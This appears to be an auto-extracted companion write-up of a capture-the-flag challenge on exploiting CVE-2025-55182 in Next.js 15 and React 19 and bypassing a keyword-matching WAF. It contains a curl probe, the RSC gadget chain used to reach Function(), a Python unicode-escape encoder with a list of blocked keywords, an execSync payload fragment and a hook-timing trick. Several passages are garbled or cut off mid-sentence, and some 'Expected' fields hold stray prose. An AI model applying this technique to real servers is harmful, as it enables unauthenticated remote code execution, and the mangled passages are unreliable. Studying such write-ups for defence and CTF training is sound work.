# React2Shell — WAF Bypass Edition

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-80D20AD54A8DEB85`
> Repository: turan-sec/cyberhackconf-2026-writeups
> Original path: web/react2shell/README.md
> Source: https://github.com/turan-sec/cyberhackconf-2026-writeups/blob/dfe53e6f25be99e66c21152e77343fad0cd1f590/web/react2shell/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `file_upload`
**Platform:** Unknown
**Difficulty:** 

## Description

TechMart is an elite PC hardware store built on Next.js 15 and React 19. They've deployed a state-of-the-art SecureShield WAF to protect their checkout server action from injection attacks. Can you break through the WAF and get RCE on the server? Target: http://:3000/ CVE: CVE-2025-55182 (CVSS 10.0)

## Concept

TechMart is an elite PC hardware store built on Next.js 15 and React 19. They've deployed a state-of-the-art SecureShield WAF to protect their checkout server action from injection attacks. Can you break through the WAF and get RCE on the server? Target: http://:3000/ CVE: CVE-2025-55182 (CVSS 10.0)

## Objective

Reproduce the documented solution for React2Shell — WAF Bypass Edition and recover the flag.

## Prerequisites

- Install: npm install next@latest react@latest react-dom@latest

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 2.1 Technology Fingerprinting
- 2.2 Finding the Server Action
- 2.3 WAF Discovery
- 3.2 The Gadget Chain

## Tools

curl, python, file

## Phases

### analysis: 2.1 Technology Fingerprinting

Loading the homepage reveals the stack in the HTML: Response headers show: This immediately flags Next.js 15.0.0 + React 19.0.0 as potentially vulnerable to CVE-2025-55182.

Documented artifact:

**Expected:** X-Powered-By: Next.js
X-WAF-Version: 2.1.4

### analysis: 2.2 Finding the Server Action

Clicking "Add to Cart" on any product and then "Place Order" shows a network request: The next-action header identifies a Next.js Server Action — a server-side function called directly from the browser via RSC. The 40-character hex value is the action's SHA-1-like identifier, deterministic from the build.

Documented artifact:
POST /
next-action: 0967c4afc8b2c18af6ee6906adf4e74045dea257
content-type: multipart/form-data; boundary=...

**Expected:** shows a network request: The next-action header identifies a Next.

### recon: 2.3 WAF Discovery

Sending a raw payload with child_process: Returns: The WAF has 20 rules (SS-001 through SS-020) blocking dangerous keywords:

```bash
curl -X POST http://target:3000/ \
  -H "next-action: 0967c4afc8b2c18af6ee6906adf4e74045dea257" \
  -H "content-type: text/plain;charset=UTF-8" \
  --data-raw '{"x":"child_process"}'
```

**Expected:** HTTP/1.1 403 Forbidden
X-WAF-Rule: SS-003

### analysis: 3.2 The Gadget Chain

The RSC decoder processes each multipart field as a chunk with a numeric ID. Chunks can reference each other using $@N (deferred reference) and traverse object paths using $1:path:path syntax. The exploit uses three gadgets: Gadget 1 — Thenable creation via $1:proto:then When a chunk's then property is set to $1:proto:then, the decoder accesses chunk0.proto.then = Chunk.prototype.then. This makes chunk0 look like a thenable (a Promise-like object). JavaScript's Promise resolution mechanism then

```js
// Inside the RSC decoder's "B" case handler:
e._formData.get(e._prefix + t)  // = Function(JS_CODE + "1337")
```

### analysis: 3.4 The `apply(null, j)` Constraint

After decodeReply resolves, Next.js calls: Critical: Function.prototype.apply requires its second argument to be array-like. If our code calls arguments0, then j = "flag_string" and o.apply(null, "flag_string") throws: Fix: Call arguments0 => null}]) to resolve decodeReply with a valid array. This passes (null, {get:()=>null}) to the action function.

```js
let o = (await n.__next_app__.require(y))[ACTION_ID]
let i = await o.apply(null, j)   // j = decoded reply value
```

**Expected:** TypeError: CreateListFromArrayLike called on non-object

### analysis: 4.1 The Core Insight

The WAF inspects raw bytes of the request body. It does NOT decode JSON unicode escape sequences before pattern matching. React's RSC parser, however, fully decodes JSON unicode escapes when processing string values. This creates a gap:

**Expected:** WAF sees:   \u0063\u0068\u0069\u006C\u0064\u005F\u0070\u0072\u006F\u0063\u0065\u0073\u0073
WAF match:  NO MATCH (raw bytes ≠ "child_process")
RSC parses: "child_process" ✓

### analysis: 4.2 Encoding Implementation

All blocked keywords in the JS code, the then reference path, and the get reference path are encoded using this function.

```python
def uni_encode(text, words_to_block):
    for word in sorted(words_to_block, key=len, reverse=True):
        encoded = ''.join('\\u{:04X}'.format(ord(c)) for c in word)
        text = text.replace(word, encoded)
    return text

BLOCKED = ['__proto__', 'constructor', 'mainModule', 'child_process',
           'execSync', 'require', 'process', 'eval', 'Function']
```

### exfiltration: 4.3 Critical Pitfall: `json.dumps` Double-Escaping

Using Python's json.dumps() to build the payload will double-escape unicode sequences: The payload must be manually constructed as a string, never through json.dumps.

```python
# BAD - json.dumps turns \u0063 into \\u0063 in raw bytes:
field0 = json.dumps({"_prefix": enc_code})
# → "_prefix":"\\u0063\\u0068..." (backslash-u, not \u sequence)
# → RSC parser sees literal "\u0063", not decoded char

# GOOD - manual string concatenation preserves \uXXXX as-is:
field0 = '{"_prefix":"' + enc_code + '"}'
# → "_prefix":"\u0063\u0068..." (proper JSON unicode escape)
```

### analysis: 4.4 The `value` Field Format

The value field must contain a JSON string whose decoded value is {"then":"$B1337"}. This requires double-encoding:

```python
# The raw bytes in the payload must be: {"then":"$B1337"}  (outer JSON string)
# Which means the value field raw bytes are: {\"then\":\"$B1337\"}
# Python string to produce those raw bytes:
value_encoded = '{\\"then\\":\\"$B1337\\"}'
```

### analysis: 4.5 Single-Quote Rule

JS string literals in the payload must use single quotes, not double quotes. Any literal " in the JS code would break the JSON string embedding in _prefix.

```python
# BAD:
"req['child_process']['execSync']('cat /flag.txt')"
# ← Wait, this uses single quotes ✓

# Double quotes would break the JSON:
# "req[\"child_process\"]..."  ← literal " in JS = JSON parse error
```

### analysis: 4.6 Arrow Functions vs `function()`

The WAF blocks /Function\s*\(/i (SS-019). Using function(){} in lowercase would also match if the WAF had that rule. Arrow functions (x) => {} avoid this entirely:

```js
// Blocked (if WAF matched function keyword):
na['require'] = function(y) { ... }

// Safe - arrow function:
na['require'] = (y) => { ... }
```

### recon: 5.1 Timing Discovery

By reading the Next.js compiled runtime (app-page.runtime.prod.js), we find the action dispatch flow: Key insight: n.next_app.require(y) executes after our RCE code runs. If we replace n.next_app.require with an interceptor during RCE, our interceptor will be called when the action module loads.

```js
// Inside the server action handler:
if (ro(e)) {  // multipart/form-data path
    let { decodeReply: n, ... } = require("react-server/...");
    // n = decodeReply (inner scope, shadows outer n)

    j = await n(r, a, {temporaryReferences: p})  // OUR RCE RUNS HERE
    //                                            ^^^^^^^^^^^^^^^^^^^
}

// After the if block — outer scope n = cart page module:
try { y = y ?? rf(w, a) } catch(e) { ... }
let o = (await n.__next_app__.require(y))[w]  // CALLED AFTER RCE
//                ^^^^^^^^^^^^^^^^^^^^^^^^
//                THIS FIRES AFTER decodeReply RESOLVES
let i = await o.apply(null, j)
```

## Lessons Learned

- CVE-2025-55182: Affects Next.js 15.0.0–15.0.4 + React 19.0.0.
- Any app with Server Actions is potentially exploitable — unauthenticated, single request.
- WAF bypass via encoding: When a WAF checks raw bytes but the parser decodes representations (unicode escapes, percent encoding, etc.), there's always a bypass.
- The solution is server-side input validation AFTER decoding, not before.
- Timing matters in async code: Understanding *when* each piece of code runs (decodeReply vs.
- action call) is essential for placing hooks at the right moment.

## Source

- Repository: `turan-sec/cyberhackconf-2026-writeups`
- Path: `web/react2shell/README.md`
- Commit: `dfe53e6f25be99e66c21152e77343fad0cd1f590`
- URL: https://github.com/turan-sec/cyberhackconf-2026-writeups/blob/dfe53e6f25be99e66c21152e77343fad0cd1f590/web/react2shell/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
